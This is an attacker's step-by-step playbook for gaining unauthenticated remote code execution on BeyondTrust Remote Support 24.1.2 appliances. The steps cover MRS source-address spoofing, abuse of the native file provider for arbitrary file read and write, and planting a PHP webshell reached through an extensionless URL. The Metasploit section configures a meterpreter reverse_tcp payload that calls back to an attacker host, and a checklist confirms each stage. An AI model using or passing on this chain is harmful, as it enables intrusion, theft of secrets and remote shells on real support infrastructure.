# BeyondTrust Remote Support — MRS Origin Spoofing Field Playbook

## Scope & Preconditions

| Item | Value |
|---|---|
| Target build validated | Remote Support 24.1.2 (appliance-side) |
| Access required | Unauthenticated network access to the public issue menu + thin chat; a reachable public issue ID |
| Other builds | Not validated — treat as unverified on any other release |
| Module | `exploit/linux/http/beyondtrust_rs_mrs_file_upload` (Metasploit) |
| Dependencies | HTTPS listener on attacker host; payload matching selected TARGET |

> Applies to the unpatched tested build. Where a step depends on build-specific behavior, it is flagged inline.

---

## Technique: Guest Session Dual-Key Acquisition

**When to use:** You have a reachable public issue ID and the issue menu exposes session start + thin chat. This is the entry point for every downstream MRS technique.

**Preconditions:** Public issue menu enabled; thin chat reachable; tested on 24.1.2.

1. Start a session via the public issue menu. Call `POST /api/start_session` and capture the two issued guest keys.
2. Bind one key as a **native customer** by connecting to `/nw`. This client speaks MRS through `brain` and yields an MRS server address the appliance trusts as an operator endpoint.
3. Bind the other key as a **thin customer** by connecting through `thin-scc-wrapper`. It accepts an unexpired `sdcust` key and starts `thin-scc` **on the appliance without representative approval**.
4. From the thin client session, query `Director.GetGatewaySessionValues` using the thin key. Extract the worker’s dispatcher address and its conference key.
5. Record, per target:
   - thin worker dispatcher address (`node:router:handler`)
   - conference key
   - native MRS server address (from the native customer connection)

| Value | Source |
|---|---|
| Conference key | `Director.GetGatewaySessionValues` via thin key |
| Worker dispatcher | Same response |
| Native server address | Native customer (`/nw`) session |

---

## Technique: Forging a Local MRS Source Address

**When to use:** The worker rejects customer-sourced MRS messages but forwards other caller-supplied source addresses. Needed for any direct MRS message to the worker dispatcher.

**Preconditions:** Knowledge of the worker dispatcher address and conference key from the dual-key step.

**MRS address layout:** `node:router:handler`, 36-byte little-endian header.

| Offset | Field |
|---|---|
| `0x04` | source node |
| `0x08` | source router |
| `0x0c` | destination node |
| `0x10` | destination router |
| `0x14` | destination handler |
| `0x24` | payload start |

1. On the tested build the thin worker's main dispatcher is **handler `2048`**. Confirm the handler from the dispatcher address you obtained rather than assuming it elsewhere.
2. Understand the two checks:
   - **Network-ingress check** rejects a message whose *source router* equals the appliance's actual router ID, but forwards any other caller-supplied source router.
   - **Local-address predicate** accepts the *correct node* when the source router is either the actual router ID **or reserved router `1`**.
3. Set the message source router to **1**, keeping the source node correct. This makes the message read as local to the worker.
4. Send. An ordinary (unmodified) customer source is expected to be rejected — use that as the negative control before believing a success.
5. Verify by observing a response to the forged source, or a worker-side action (file read/write) that a customer could not otherwise trigger.

| Field | Value to set |
|---|---|
| source node | correct node (unchanged) |
| source router | `1` (reserved) |
| destination handler | worker's dispatcher handler (e.g. `2048` on tested build) |
| payload | operation-specific (see below) |

---

## Technique: Native File Transfer Provider Selection

**When to use:** You need appliance-side filesystem access (read or write). The session provider delegates FS operations to the customer browser; the native provider runs on the appliance.

**Preconditions:** Forged local source accepted by the worker; conference key for the target session.

1. Send `LocalFileTransfer` to the thin worker's dispatcher using its **conference key** and `ftsName=local`. The `ftsName=local` value selects the native appliance provider rather than the browser-backed session provider.
2. Note the handler's response-address check: `responseAddress` is validated **only when nonempty**. Omitting it lets the operation start.
3. Expect a `0:0:0` mailbox error when the later response is delivered. **This is not a transfer failure** — do not abort on it.
4. Choose direction:
   - `DownloadAnonymousFiles` = bytes **into** the appliance (write).
   - `UploadFiles` = native file **out** of the appliance (read).

---

## Technique: Writing a File to the Appliance (DownloadAnonymousFiles)

**When to use:** Arbitrary write on the appliance with the worker user's filesystem permissions.

**Preconditions:** `LocalFileTransfer`/`ftsName=local` accepted; a native MRS server address you control reachable from the appliance; a matching `downloadToken`.

1. Invoke `DownloadAnonymousFiles` against the thin worker dispatcher with:
   - an **absolute path** on the appliance
   - `serverAddress` = MRS server address controlled by your native customer
   - a `downloadToken` matching that server address
2. The worker requests `get anonymous file` over that MRS connection and writes the returned bytes through the native provider.
3. Expect the receiver to write a temporary file named `<name>.n$t`, then rename it onto the chosen path. Account for the rename in timing checks.
4. Keep the target path inside the worker's permitted filesystem — write access is bounded by the worker's permissions and **no `../` traversal is required** (or useful).

| Field | Value |
|---|---|
| path | absolute appliance path |
| serverAddress | native MRS server address under your control |
| downloadToken | matching token for that server |
| observed artifact | `<name>.n$t` temp file → renamed final path |

---

## Technique: Reading a File from the Appliance (UploadFiles)

**When to use:** Reconnaissance of appliance configuration, install paths, or secrets readable by the worker.

**Preconditions:** Native provider selected; worker permissions permit reading the target file.

1. Send `UploadFiles` to have the appliance return a native file over the native provider.
2. Read `/proc/self/environ` first. It exposes **`BG_app_root`**, so the installation directory does not need to be guessed.
3. Use `BG_app_root` to derive other appliance paths rather than guessing directory names.
4. When consuming the returned procfs stream, do **not** stop at the advertised length: procfs can report **size zero** while still streaming data. Read to **EOF**.

| Source | Purpose |
|---|---|
| `/proc/self/environ` | obtain `BG_app_root` (install dir) |
| procfs files | read to EOF, ignore advertised size |

---

## Technique: Arbitrary Write to Webroot → PHP Execution

**When to use:** You have a native file write and want code execution on the appliance.

**Preconditions:** `BG_app_root` known; worker can write to the derived document root; PHP handler present on the appliance.

1. Derive the public document root: append `/app/www/public` to `BG_app_root` (this was the writable PHP-executable root on the tested appliance).
2. Write the PHP file to that directory using `DownloadAnonymousFiles`. Example target: `name.php`.
3. Understand the routing constraint (not an extension bypass):
   - direct requests to `.php` URLs return **404** via `.htaccess`
   - **extensionless** URLs are rewritten to an existing `.php` file
4. Request `/name` (extensionless) to trigger execution.
5. Expect execution as the **site user**, not root. Do not assume root privileges.

| Request | Result |
|---|---|
| `/name.php` | 404 (`.htaccess`) |
| `/name` | rewritten to `name.php`, executes as site user |

---

## Technique: Metasploit Automation

**When to use:** End-to-end execution of the chain — dual guest sessions, worker discovery, environment read, native transfer, extensionless PHP request.

**Preconditions:** Metasploit with the module present; HTTPS listener on attacker host; reachable public issue ID; payload compatible with the selected TARGET.

1. Select the module and configure the target.

```
use exploit/linux/http/beyondtrust_rs_mrs_file_upload
set RHOSTS
set SSL true
set ISSUE
set TARGET 0
set PAYLOAD php/meterpreter/reverse_tcp
set LHOST
- run verbose=true
```

2. TARGET selection:
   - `TARGET 0` → runs PHP
   - `TARGET 1` → wraps a Unix command in PHP
3. If automatic environment discovery fails, set **`WritableDir`** to override the native public directory.
4. Read the module's `check` output critically: it detects a **version** only. It does **not** prove the origin bypass or the transfer succeeded. Verify the write and the executed callback independently.

| Option | Meaning |
|---|---|
| `ISSUE` | reachable public issue ID |
| `SSL` | use HTTPS to the appliance |
| `TARGET` | `0` PHP, `1` Unix command in PHP |
| `WritableDir` | override for native public directory |

---

## Verification Checklist

| Step | Success signal | Failure signal |
|---|---|---|
| Dual guest keys | two keys issued; thin client connects without representative approval | only one key, or thin client demands approval |
| Worker discovery | `GetGatewaySessionValues` returns dispatcher + conference key | empty values |
| Origin spoof | worker acts on forged source (router `1`) | ingress rejection of customer source |
| Native provider | operation starts with `responseAddress` omitted | provider rejected; `ftsName` not `local` |
| Write | `<name>.n$t` appears, then renamed target exists | only temp file, no rename |
| Read | stream received to EOF (ignore advertised size) | truncated at reported length |
| Code exec | callback on `/name` | 404 on `/name` and `/name.php` |
| Noise to ignore | `0:0:0` mailbox error on response delivery | — |

---

## Caveats

- Findings are build-specific to **24.1.2**; re-validate dispatcher handler IDs, ingress checks, and local-address predicate on other releases.
- The module's thin-client protocol fields were taken from the tested browser client; compatibility with other Remote Support releases is unestablished.
- Module `check` result is version detection, not proof of exploitability.
- Writes are bounded by the worker user's filesystem permissions; execution identity is the site user, not root.
